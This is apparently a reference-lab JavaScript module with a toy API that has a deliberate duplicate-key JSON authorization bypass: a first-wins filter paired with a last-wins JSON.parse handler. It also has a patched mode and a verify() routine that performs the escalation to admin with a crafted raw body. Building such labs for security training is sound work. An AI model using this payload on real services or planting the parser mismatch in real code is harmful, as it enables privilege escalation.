// Reference lab: the property filter parses the JSON body FIRST-wins (a hand-written
// parser), the handler parses it with JSON.parse (LAST-wins). Vulnerable:
// {"role":"member","role":"admin"} passes the filter as member and is applied as admin.
// Patched: duplicate keys are rejected before either parser acts.
import { client, json, serve, sessions } from './_kit.mjs';

export const meta = { playbook: 'json-duplicate-key-authz-bypass' };
const USERS = new Map([['casey', { password: 'casey-ref-2026' }]]);

/** Minimal JSON parser where the FIRST duplicate key wins; reports whether any key repeated. */
function parseFirstWins(src) {
  let i = 0;
  let dup = false;
  const ws = () => {
    while (/\s/.test(src[i] ?? '')) i++;
  };
  const value = () => {
    ws();
    const c = src[i];
    if (c === '{') {
      i++;
      const o = {};
      ws();
      if (src[i] === '}') return i++, o;
      for (;;) {
        ws();
        const k = value();
        ws();
        if (src[i++] !== ':') throw new Error('expected :');
        const v = value();
        if (Object.prototype.hasOwnProperty.call(o, k)) dup = true;
        else o[k] = v;
        ws();
        if (src[i] === ',') i++;
        else if (src[i] === '}') return i++, o;
        else throw new Error('expected , or }');
      }
    }
    if (c === '[') {
      i++;
      const a = [];
      ws();
      if (src[i] === ']') return i++, a;
      for (;;) {
        a.push(value());
        ws();
        if (src[i] === ',') i++;
        else if (src[i] === ']') return i++, a;
        else throw new Error('expected , or ]');
      }
    }
    const m = /^(?:"(?:[^"\\]|\\.)*"|-?\d+(?:\.\d+)?(?:[eE][+-]?\d+)?|true|false|null)/.exec(src.slice(i));
    if (!m) throw new Error('unexpected token');
    i += m[0].length;
    return JSON.parse(m[0]);
  };
  const v = value();
  ws();
  if (i !== src.length) throw new Error('trailing data');
  return { value: v, dup };
}

export function start({ patched }) {
  const auth = sessions(USERS);
  const profiles = new Map([['casey', { username: 'casey', displayName: 'Casey', role: 'member' }]]);
  return serve((req, res, url, raw) => {
    if (req.method === 'GET' && url.pathname === '/api')
      return json(res, 200, { routes: ['POST /api/login', 'GET /api/me', 'PATCH /api/me {displayName, role}', 'GET /api/admin/export  (role admin)'] });
    if (req.method === 'POST' && url.pathname === '/api/login') {
      let b;
      try {
        b = JSON.parse(raw);
      } catch {}
      const token = auth.login(b);
      return token ? json(res, 200, { token }) : json(res, 401, { error: 'invalid credentials' });
    }
    const user = auth.user(req);
    if (!user) return json(res, 401, { error: 'login required' });
    const me = profiles.get(user.name);
    if (req.method === 'GET' && url.pathname === '/api/me') return json(res, 200, me);
    if (req.method === 'GET' && url.pathname === '/api/admin/export')
      return me.role === 'admin' ? json(res, 200, { export: 'ADMIN-EXPORT-MARKER' }) : json(res, 403, { error: 'admin only' });
    if (req.method === 'PATCH' && url.pathname === '/api/me') {
      let checked;
      try {
        checked = parseFirstWins(raw);
      } catch {
        return json(res, 400, { error: 'invalid JSON' });
      }
      if (patched && checked.dup) return json(res, 400, { error: 'duplicate keys are not allowed' });
      if ('role' in checked.value && checked.value.role !== me.role) return json(res, 403, { error: 'role cannot be changed' });
      const applied = JSON.parse(raw); // the handler's parser: last duplicate wins
      for (const k of ['displayName', 'role']) if (typeof applied[k] === 'string') me[k] = applied[k];
      return json(res, 200, me);
    }
    return json(res, 404, { error: 'not found' });
  });
}

export async function verify(base) {
  const http = client(base);
  const token = (await http('POST', '/api/login', { body: { username: 'casey', password: 'casey-ref-2026' } })).json.token;
  const raw = (s) => ({ token, headers: { 'content-type': 'application/json' }, body: s }); // raw string: JSON.stringify would drop a duplicate
  await http('GET', '/api');
  const ctl = await http('PATCH', '/api/me', raw('{"role":"admin"}'));
  const reverse = await http('PATCH', '/api/me', raw('{"role":"admin","role":"member"}'));
  const hit = await http('PATCH', '/api/me', raw('{"displayName":"Casey","role":"member","role":"admin"}'));
  const after = (await http('GET', '/api/me', { token })).json;
  const admin = await http('GET', '/api/admin/export', { token });
  return {
    control: ctl.status === 403 && reverse.status >= 400 && reverse.status < 500, // refused either way (403 filter, or 400 duplicate rejected)
    controlEvidence: `role alone ${ctl.status}, reverse order ${reverse.status}`,
    ok: after.role === 'admin' && admin.status === 200,
    evidence: `{"role":"member","role":"admin"} → ${hit.status}, role now ${after.role}, export ${admin.status}`,
    steps: ['map-write-surface', 'baseline-filter', 'duplicate-key', 'verify-privilege'],
  };
}
